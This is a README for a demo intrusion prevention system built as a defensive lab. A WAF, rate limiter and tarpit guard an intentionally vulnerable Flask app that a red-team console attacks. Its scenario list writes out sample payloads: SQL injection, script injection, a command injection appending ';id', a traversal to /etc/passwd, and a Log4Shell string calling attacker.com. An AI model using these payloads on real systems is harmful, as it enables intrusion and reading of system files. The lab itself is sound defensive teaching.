# Guardian IPS — 4-Stage Intrusion Prevention Pipeline

> **A live demonstration of a multi-layer Network Intrusion Prevention System (NIPS)**
> built with kernel-level traffic interception, ML-based fingerprinting, behavioral analysis, 
> WAF payload inspection, and an adaptive honeypot (tarpit).

---

## Architecture Overview

```
Attacker ──→ iptables NFQueue
              └─ Stage 1 · ML Kernel Engine     (TLS fingerprinting, bot detection)
                  └─ TLS Reverse Proxy :443
                      ├─ Stage 2 · Behavioral    (rate limiter, DirBust detection)
                      ├─ Stage 3 · WAF           (SQLi, XSS, CMDi, tool signatures)
                      └─ Stage 4 · Tarpit        (adaptive backoff, honeypot)
                          └─ Backend App :8000   (intentionally vulnerable Flask app)
```

### Defence Stages

| Stage | Component | What it catches |
|-------|-----------|-----------------|
| 1 | Kernel ML Engine | CLI bots via TLS fingerprint (`curl`, `wget`, `python`, `node`) |
| 2 | Behavioral Tracker | Volumetric floods (>6 req/10s), directory busting (≥3 404s) |
| 3 | Deep-Payload WAF | SQLi, XSS, CMDi, Path Traversal, Log4Shell, Shellshock, bad User-Agent |
| 4 | Adaptive Tarpit | Exponential backoff (2ⁿ seconds) — drains attacker resources |

---

## Running the Demo (Simulation Mode)

### Prerequisites
```bash
sudo apt-get install docker-compose-plugin iptables
pip install playwright requests flask
playwright install chromium firefox
```

### Start the Pipeline (Docker)
```bash
# Clean state + launch all services
sudo iptables -t raw -F
sudo docker compose down && sudo docker compose up --build -d
```

This starts:
- **Port 443** — TLS Reverse Proxy + IPS (Stages 2–4)
- **Port 8000** — Vulnerable target application
- **Port 8080** — Blue Team SOC Dashboard

### Start the Attack Console (Host)
```bash
sudo ../.venv/bin/python3 attack_center/app.py
# Visit: http://localhost:5050
```

### Open the Blue Team Dashboard
```
http://localhost:8080
```

---

## Dashboard Controls

| Control | Location | Function |
|---------|----------|----------|
| **Shield Toggle** | Stats bar / Control tab | Toggles IPS on/off for raw vulnerability demonstration |
| **Manual Block** | Blocks tab | Block an IP with optional duration (5m / 15m / 30m / 1h / Permanent) |
| **Release IP** | Blocks tab → each item | Unblock a single IP (clears behavioral history + grants 30s grace period) |
| **Release All** | Blocks tab / Control tab | Clears all IP bans and resets behavioral counters |
| **Full Reset** | Control tab / Stats bar | Wipes all events, blocks, and history — fresh start |
| **Pipeline Overview** | Overview tab | Shows all 4 stages, network flow, and system architecture |

---

## Attack Scenarios (use from :5050 Attack Console)

### Stage 2 — Behavioral / Rate Limiter
- **Flood Attack** — fires 6+ requests rapidly → triggers volumetric block
- **Directory Busting** — sequential 404s → triggers DirBusting detection
- **API Scraping** — 8 rapid API hits → triggers behavioral limit

### Stage 3 — WAF
- **SQLi** — `' OR 1=1 --` in search query → SQL Injection detected
- **XSS** — `<script>` in comment body → XSS detected
- **CMDi** — `/api/ping?host=127.0.0.1; id` → Command Injection detected
- **LFI** — `/api/download?file=../../../etc/passwd` → Path Traversal detected
- **Log4Shell** — `${jndi:ldap://attacker.com/a}` in User-Agent → detected
- **cli_curl / cli_wget / cli_python / cli_axios** — Automated tool User-Agent → blocked

### Stage 4 — Adaptive Tarpit
After any block, subsequent requests from the same IP encounter escalating delays:
- 1st offence: 2 seconds
- 2nd offence: 4 seconds
- 3rd offence: 8 seconds (and so on, capped at 60s)

### Demonstrating IPS Off vs On
1. Block an attack manually in the dashboard
2. Click **Toggle Shield → OFFLINE**
3. Re-run the same attack → it hits the vulnerable backend directly
4. Toggle **ONLINE** again → next attack is intercepted

---

## Factory Reset (when stuck)
```bash
# On host:
sudo iptables -t raw -F
sudo docker compose down && sudo docker compose up --build -d
```

---

## Project Structure

```
guardian-pipeline/
├── main.py                  # Stage 1: NFQueue + ML kernel thread
├── proxy.py                 # TLS reverse proxy + stages orchestrator
├── logger.py                # Shared SQLite event/block store
├── entrypoint.sh            # iptables rule setup + Python launcher
├── docker-compose.yml       # Single-container host-network deployment
├── Dockerfile
├── requirements.txt
│
├── guardian_ml/             # Stage 1: ML TLS fingerprinting engine
│   ├── engine.py            # JA3-style feature extraction + Decision Tree
│   ├── dt_model.pkl         # Pre-trained scikit-learn model
│   └── feature_map.json     # One-hot encoding column map
│
├── guardian_behavior/       # Stage 2: Behavioral rate limiter
│   └── tracker.py           # SQLite-backed request counter
│
├── guardian_waf/            # Stage 3: Web Application Firewall
│   └── engine.py            # Regex-based payload scanner
│
├── guardian_defense/        # Stage 4: Tarpit defense
│   └── engine.py            # Adaptive exponential backoff
│
├── dashboard/
│   └── app.py               # Blue Team SOC (Flask, port 8080)
│
├── vulnerable_app/
│   └── app.py               # Intentionally vulnerable target (port 8000)
│
├── attack_center/
│   └── app.py               # Red Team console (Flask + Playwright, port 5050)
│
└── PRODUCTION_REFERENCE.md  # Production deployment architecture
```

---

## Tech Stack (Simulation)

- **Language**: Python 3.11
- **Kernel Hook**: `netfilterqueue` + `scapy` for raw packet processing
- **ML Model**: scikit-learn Decision Tree (TLS feature classification)
- **WAF**: Custom regex engine
- **Proxy**: Python `http.server.BaseHTTPRequestHandler` with `ssl.SSLContext`
- **DB**: SQLite (shared across all components)
- **Dashboard**: Flask + vanilla JS (zero dependencies)
- **Attack Simulation**: Playwright (Chromium/Firefox) + CLI subprocess calls
